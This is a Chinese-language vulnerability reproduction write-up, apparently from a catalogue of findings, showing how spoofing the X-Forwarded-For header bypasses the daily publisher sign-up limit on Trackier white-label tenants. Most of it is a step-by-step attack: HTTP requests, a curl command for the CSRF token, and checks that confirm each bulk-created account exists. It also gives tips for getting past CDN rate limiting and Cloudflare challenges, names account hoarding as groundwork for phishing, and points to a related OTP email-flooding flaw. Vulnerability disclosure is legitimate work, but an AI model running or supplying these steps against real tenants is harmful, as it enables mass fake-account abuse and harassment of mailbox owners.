# Trackier 白标租户 Publisher 注册每日上限：按可伪造 X-Forwarded-For 统计 → 无限批量注册

## 资产定位 / 指纹
- 入口：`https://app.<tenant>.trackier.io/register.html`（Trackier 白标租户，PHP + SwiftMVC）
- Publisher 自助注册（表单字段：`name` / `email` / `password`(base64 明文) / `skype` / `action=register` / `token`）
- 服务端限额提示（原文）：`Signup Publisher Register Per Day Signup Limit Reached!`
- 成功跳转：`302 Location: /thankYou.html?type=publisher`
- 待审提示：登录后正文含 `Account Approval pending!`

## 前置条件
1. 目标 HTTPS 可达，无 Cloudflare 挑战拦截；无需任何账号/登录态/验证码。
2. 一个可收信的一次性邮箱（mailsac 等），用于证明账号真实创建。
3. 需要一个已被当日额度耗尽的出口 IP 作为对照基线（同一 IP 连续注册至限额，或等自然耗尽）。

## 复现步骤

### 步骤 1：匿名取 CSRF 与会话
```http
GET /register.html HTTP/1.1
Host: app.<tenant>.trackier.io
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36
```
响应：`200 OK`（约 14KB），`Set-Cookie: PHPSESSID=...`，body 内：
```html
<input type="hidden" name="token" value="<CSRF>">
```
```bash
curl -sk -c jar.txt https://app.<tenant>.trackier.io/register.html -o reg.html
grep -o 'name="token"[^>]*value="[^"]*"' reg.html
```

### 步骤 2：限额态基线（账号未创建）
```http
POST /register.html HTTP/1.1
Host: app.<tenant>.trackier.io
Cookie: PHPSESSID=<SID>
Content-Type: multipart/form-data; boundary=----X

------X
Content-Disposition: form-data; name="name"

t
------X
Content-Disposition: form-data; name="email"

<mailbox1>@mailsac.com
------X
Content-Disposition: form-data; name="password"

<base64(明文口令)>
------X
Content-Disposition: form-data; name="skype"

t
------X
Content-Disposition: form-data; name="action"

register
------X
Content-Disposition: form-data; name="token"

<CSRF>
------X--
```
响应：
```http
HTTP/1.1 200 OK
```
正文含：`Signup Publisher Register Per Day Signup Limit Reached!`（无 302，账号未创建）

### 步骤 3：仅加 X-Forwarded-For → 成功建号
同一请求体，换全新 email 与新 CSRF，仅增加一个请求头：
```http
X-Forwarded-For: 54.201.11.22
```
响应：
```http
HTTP/1.1 302 Found
Location: /thankYou.html?type=publisher
```
（body 0B）

### 步骤 4：确认账号真实存在
```http
POST / HTTP/1.1
Host: app.<tenant>.trackier.io
Content-Type: application/x-www-form-urlencoded

action=login&token=<新CSRF>&email=<mailbox2>@mailsac.com&password=<明文口令>
```
响应：`200 OK`，正文含 `Account Approval pending!`（而非 `Invalid credentials`）→ 账号已真实创建。

### 步骤 5：头选择性对照（排除通配放行）
| 请求头 | 结果 |
|---|---|
| `X-Forwarded-For: 54.201.11.22` | 302 `/thankYou.html?type=publisher`（绕过成功） |
| `X-Forwarded-For: 54.201.11.25, <真实出口IP>` | 302 成功（链式值也生效） |
| `X-Real-IP: 54.201.11.23` | 200 / 限额页（无效） |
| `Client-IP: 54.201.11.24` | 200 / 限额页（无效） |

## 判据
1. 无 XFF 时返回 200 + `Signup Publisher Register Per Day Signup Limit Reached!`，且该邮箱登录为 `Invalid credentials`（限额与未建号双证）。
2. 仅加 XFF 后返回 302 `/thankYou.html?type=publisher`，且该邮箱登录返回 `Account Approval pending!`（真实建号）。
3. `X-Real-IP` / `Client-IP` 不改变限额判定 → 排除“所有代理头都被信任”的可能，定位到 XFF 是唯一计数键。

## 失败时的常见原因
1. **加 XFF 仍 200 限额页**：前置 CDN/网关覆盖或剥离了 XFF；试把伪造 IP 放在链首，或直接换出口 IP 复核是否为“按 XFF 计数”而非“按连接 IP”。
2. **302 成功但登录 Invalid credentials**：该邮箱此前已注册，Trackier 对重复邮箱不建新号；换从未使用的邮箱。
3. **返回 `Token Expired` / 其它校验文案**：CSRF 一次性且绑会话，复用或跨 jar 都会失败；每发前重新 `GET /register.html`。
4. **429 / 403 / Cloudflare challenge**：租户前置 CDN 层限流，与业务层限额无关；换出口或试路径大小写变体。
5. **建号后无法登录**：password 字段提交的是 **base64(明文)**，发成明文会导致建号但口令不匹配，误判为“未创建”。

## 影响与边界
- 任何匿名者可绕开每日注册上限，无限批量创建待审 publisher 账号（账号池囤积、后续社工/钓鱼铺垫），并说明该租户其它按 IP 的风控同样建立在客户端可控头上。
- 可与同产品条目 `trackier-publisher-send-verification-code-no-ratelimit-mailb` 组合：`/publisher/sendVerificationCodeToEmail.json` 无频控，可对任意邮箱重复投递 OTP 邮件。
- 边界：只绕过按 IP 的每日上限，不绕过邮箱唯一性校验与人工审核；建出的账号仍为 pending 状态。